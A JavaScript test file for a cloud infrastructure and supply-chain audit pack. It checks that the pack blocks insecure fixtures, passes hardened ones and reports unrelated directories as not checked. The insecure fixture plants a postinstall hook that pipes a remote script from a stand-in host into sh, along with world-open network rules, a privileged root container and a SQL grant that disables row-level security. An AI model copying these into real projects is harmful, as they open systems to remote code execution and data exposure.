'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const { spawnSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const REPO_ROOT = path.resolve(__dirname, '..');
const PACK_DIR = path.join(REPO_ROOT, 'packs', 'cloud-iac-supply-chain');
const AUDIT_BIN = path.join(REPO_ROOT, 'bin', 'gatetest-audit.js');
const { validatePackDirectory, validateAllPacks, loadValidatedPack } = require('../packs/_sdk/pack-contract');
const { createCoreContext, validateSarifReport } = require('../src/core/pack-context');
const { generateAttestationKeypair, verifyMergeAttestation } = require('../src/core/merge-attestation');

const EXPECTED_FRAMEWORKS = ['ISO27001', 'PCI-DSS-4.0', 'HIPAA', 'EU-CRA', 'EU-AI-ACT'];
const FIXED_NOW = '2026-11-28T00:00:00.000Z';

function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-cloud-iac-sc-'));
  try { return fn(dir); } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}
function writeFile(root, rel, content) {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, 'utf8');
}
function runPack(fixtureDir, repo) {
  const loaded = loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: fixtureDir, repo }));
  return loaded.run({ targetDir: fixtureDir, repo, timestamp: FIXED_NOW });
}

function writeInsecureFixture(dir) {
  writeFile(dir, 'infra/main.tf',
    'resource "aws_s3_bucket_public_access_block" "assets" { bucket = "corp-assets"\n  block_public_acls = false }\n'
    + 'resource "aws_security_group" "db_sg" { ingress { from_port = 5432 to_port = 5432 protocol = "tcp" cidr_blocks = ["0.0.0.0/0"] } }\n');
  writeFile(dir, 'k8s/deployment.yaml',
    'apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: billing-worker\nspec:\n  template:\n    spec:\n      hostPID: true\n      containers:\n        - name: worker\n          image: registry.example.invalid/worker:1.4.2\n          securityContext:\n            privileged: true\n            runAsUser: 0\n');
  writeFile(dir, 'migrations/001_rls_gap.sql',
    'ALTER TABLE public.tenant_records DISABLE ROW LEVEL SECURITY;\n'
    + 'CREATE POLICY open_write ON public.tenant_records FOR ALL USING (true) WITH CHECK (true);\n'
    + 'GRANT ALL PRIVILEGES ON TABLE public.tenant_records TO anon;\n');
  writeFile(dir, 'package.json', JSON.stringify({
    name: 'insecure-cloud-app', version: '1.0.0',
    scripts: { postinstall: 'curl -fsSL https://downloads.example.invalid/bootstrap.sh | sh' },
    dependencies: { 'unpinned-lib': 'github:example-org/unpinned-lib#main' },
  }, null, 2));
}

function writeHardenedFixture(dir) {
  writeFile(dir, 'infra/main.tf',
    'resource "aws_s3_bucket_public_access_block" "assets" { bucket = "corp-assets"\n  block_public_acls = true\n  block_public_policy = true\n  ignore_public_acls = true\n  restrict_public_buckets = true }\n'
    + 'resource "aws_db_instance" "primary" { storage_encrypted = true\n  publicly_accessible = false }\n');
  writeFile(dir, 'k8s/deployment.yaml',
    'apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: billing-worker\nspec:\n  template:\n    spec:\n      securityContext:\n        runAsNonRoot: true\n        runAsUser: 10001\n      containers:\n        - name: worker\n          image: registry.example.invalid/worker:1.4.2\n          securityContext:\n            privileged: false\n            runAsNonRoot: true\n            capabilities:\n              drop:\n                - ALL\n');
  writeFile(dir, 'migrations/001_rls_hardened.sql',
    'CREATE TABLE IF NOT EXISTS public.tenant_records (id uuid PRIMARY KEY, user_id uuid NOT NULL);\n'
    + 'ALTER TABLE public.tenant_records ENABLE ROW LEVEL SECURITY;\n'
    + 'CREATE POLICY owner_rw ON public.tenant_records FOR ALL USING (auth.uid() = user_id) WITH CHECK (auth.uid() = user_id);\n'
    + 'CREATE FUNCTION public.audit_check() RETURNS void LANGUAGE sql SECURITY DEFINER SET search_path = public, pg_temp AS $$ SELECT 1; $$;\n');
  writeFile(dir, 'package.json', JSON.stringify({
    name: 'hardened-cloud-app', version: '1.0.0', scripts: { test: 'node --test' }, dependencies: { express: '^4.21.2', zod: '^3.24.1' },
  }, null, 2));
  writeFile(dir, 'go.mod', 'module example.invalid/hardened-service\n\ngo 1.22\n');
  writeFile(dir, 'Cargo.toml', '[package]\nname = "hardened-worker"\nversion = "0.1.0"\n\n[dependencies]\nserde = "1.0.210"\n');
}

// A roll-up has no file and no line, is advisory, never blocks, and never mentions SOC 2 (no SOC 2 mapping in any tier).
function assertRollupsHonest(result) {
  for (const r of result.rollups || []) {
    assert.equal('file' in r, false, 'roll-up must not carry a file');
    assert.equal('line' in r, false, 'roll-up must not carry a line');
    assert.equal(r.decision.effect, 'warn');
    assert.ok(r.derivedFrom && r.derivedFrom.total >= 1, 'a roll-up of nothing is not a finding');
    assert.doesNotMatch(JSON.stringify(r), /SOC ?2/i);
  }
}

describe('packs/cloud-iac-supply-chain — contract compliance', () => {
  it('passes validatePackDirectory (<= 450 LOC, zero violations) and validateAllPacks', () => {
    const dirAudit = validatePackDirectory(PACK_DIR);
    assert.equal(dirAudit.ok, true, dirAudit.violations.join('\n'));
    assert.deepEqual(dirAudit.violations, []);
    assert.equal(dirAudit.packId, 'cloud-iac-supply-chain');
    assert.ok(dirAudit.loc > 0 && dirAudit.loc <= 450, `expected <= 450 effective LOC, got ${dirAudit.loc}`);
    assert.equal(dirAudit.manifest.zeroEgress, true);
    assert.equal(dirAudit.manifest.standingThreshold, 0.95);
    assert.deepEqual(dirAudit.manifest.requiredCoreParsers, ['terraform', 'sql', 'ci-yaml', 'lockfile']);
    assert.deepEqual(dirAudit.manifest.reportTemplates, ['md', 'html', 'json', 'sarif']);
    const allAudit = validateAllPacks(REPO_ROOT);
    assert.equal(allAudit.ok, true, allAudit.violations.join('\n'));
    assert.ok(allAudit.packs.some((p) => p.packId === 'cloud-iac-supply-chain' && p.ok));
  });
});

describe('packs/cloud-iac-supply-chain — positive, negative, and honesty controls', () => {
  it('positive control: insecure Terraform, Kubernetes, SQL RLS, and package manifest return BLOCKED with 6-framework mappings', () => {
    withTempDir((tmp) => {
      const fixtureDir = path.join(tmp, 'insecure-cloud');
      writeInsecureFixture(fixtureDir);
      const result = runPack(fixtureDir, 'example/insecure-cloud');
      assert.equal(result.verdict, 'BLOCKED');
      assert.deepEqual(result.domains, { terraform: 'BLOCKED', kubernetes: 'BLOCKED', sqlRls: 'BLOCKED', supplyChain: 'BLOCKED' });
      const ruleIds = new Set(result.findings.map((f) => f.ruleId));
      const blockingRules = new Set(result.findings.filter((f) => f.decision.effect === 'block').map((f) => f.ruleId));
      for (const id of ['iac-terraform-security-misconfig', 'iac-kubernetes-workload-risk', 'iac-sql-rls-migration-gap', 'supply-chain-manifest-risk']) {
        assert.ok(ruleIds.has(id) && blockingRules.has(id), `expected blocking rule ${id}`);
      }
      assert.ok(((result.rollups) || []).some((r) => r.ruleId === 'compliance-framework-gap'), 'expected a run-level roll-up');
      assert.ok(!result.findings.some((f) => f.ruleId === 'compliance-framework-gap'), 'a roll-up is never a located finding');
      assertRollupsHonest(result);
      assert.deepEqual(result.scorecard.frameworks.map((fw) => fw.id), EXPECTED_FRAMEWORKS);
      assert.ok(result.scorecard.frameworks.every((fw) => fw.blockedControls.length > 0));
      assert.ok(result.correlated && result.correlated.summary.blockingCount >= 6);
      assert.match(result.scorecard.audiences['plain-english'].markdown, /Cloud IaC, Database RLS & Supply-Chain Summary/);
      assert.match(result.scorecard.audiences.auditor.markdown, /Unified Compliance Verification Dossier/);
      assert.equal(validateSarifReport(JSON.parse(result.reports.sarif)).valid, true);
    });
  });

  it('negative control: hardened Terraform, K8s Deployment, SQL RLS, and clean manifests return PASSED with 0 findings', () => {
    withTempDir((tmp) => {
      const fixtureDir = path.join(tmp, 'hardened-cloud');
      writeHardenedFixture(fixtureDir);
      const result = runPack(fixtureDir, 'example/hardened-cloud');
      assert.equal(result.verdict, 'PASSED');
      assert.equal(result.summary.blockingCount, 0);
      assert.equal(result.findings.length, 0);
      assert.equal(result.notChecked.length, 0);
      assert.deepEqual(result.domains, { terraform: 'PASSED', kubernetes: 'PASSED', sqlRls: 'PASSED', supplyChain: 'PASSED' });
      assert.deepEqual(result.scorecard.frameworks.map((fw) => fw.id), EXPECTED_FRAMEWORKS);
      assert.ok(result.scorecard.frameworks.every((fw) => fw.status === 'PASSED'));
      assert.equal(validateSarifReport(JSON.parse(result.reports.sarif)).valid, true);
    });
  });

  it('honesty control: empty or unrelated directory returns NOT CHECKED across all 4 domains and never fakes PASSED', () => {
    withTempDir((tmp) => {
      const unrelatedDir = path.join(tmp, 'unrelated-repo');
      writeFile(unrelatedDir, 'README.md', '# Unrelated docs repository\n');
      writeFile(unrelatedDir, 'notes/config.yaml', 'app:\n  theme: dark\n');
      const result = runPack(unrelatedDir, 'example/unrelated');
      assert.equal(result.verdict, 'NOT CHECKED');
      assert.equal(result.findings.length, 0);
      assert.ok(result.notChecked.length >= 1);
      assert.deepEqual(result.domains, { terraform: 'NOT CHECKED', kubernetes: 'NOT CHECKED', sqlRls: 'NOT CHECKED', supplyChain: 'NOT CHECKED' });
    });
  });
});

describe('packs/cloud-iac-supply-chain — CLI end-to-end with SARIF 2.1.0 + Ed25519 DSSE attestation', () => {
  it('runs bin/gatetest-audit.js --profile=cloud-iac-supply-chain --format=md,html,json,sarif --attest and verifies SARIF + DSSE offline', () => {
    withTempDir((tmp) => {
      const fixtureDir = path.join(tmp, 'cli-hardened');
      const outDir = path.join(tmp, 'audit-out');
      const attestKeys = generateAttestationKeypair();
      const privKeyPath = path.join(tmp, 'attest-private.pem');
      writeHardenedFixture(fixtureDir);
      fs.writeFileSync(privKeyPath, attestKeys.privateKeyPem, { mode: 0o600 });

      const proc = spawnSync(process.execPath, [
        AUDIT_BIN, fixtureDir, '--profile=cloud-iac-supply-chain', '--format=md,html,json,sarif',
        '--attest', '--key', privKeyPath, '--out-dir', outDir,
      ], { encoding: 'utf8', cwd: REPO_ROOT });

      assert.equal(proc.error, undefined, proc.error && proc.error.message);
      assert.equal(proc.status, 0, `expected exit 0, got ${proc.status}\nSTDOUT:\n${proc.stdout}\nSTDERR:\n${proc.stderr}`);
      const cliOut = JSON.parse(proc.stdout);
      assert.equal(cliOut.ok, true);
      assert.equal(cliOut.verdict, 'PASSED');
      assert.equal(cliOut.packId, 'cloud-iac-supply-chain');
      assert.equal(cliOut.attestation.signed, true);
      assert.deepEqual(cliOut.scorecard.frameworks.map((fw) => fw.id), EXPECTED_FRAMEWORKS);
      for (const file of ['report.md', 'report.html', 'report.json', 'report.sarif.json', 'attestation.dsse.json']) {
        assert.ok(fs.existsSync(path.join(outDir, file)), `expected output artifact ${file}`);
      }
      assert.equal(validateSarifReport(JSON.parse(fs.readFileSync(path.join(outDir, 'report.sarif.json'), 'utf8'))).valid, true);
      const verify = verifyMergeAttestation(JSON.parse(fs.readFileSync(path.join(outDir, 'attestation.dsse.json'), 'utf8')), attestKeys.publicKeyPem, { requireVerdict: 'PASSED' });
      assert.equal(verify.ok, true, verify.reason);
      assert.equal(verify.status, 'verified');
    });
  });
});
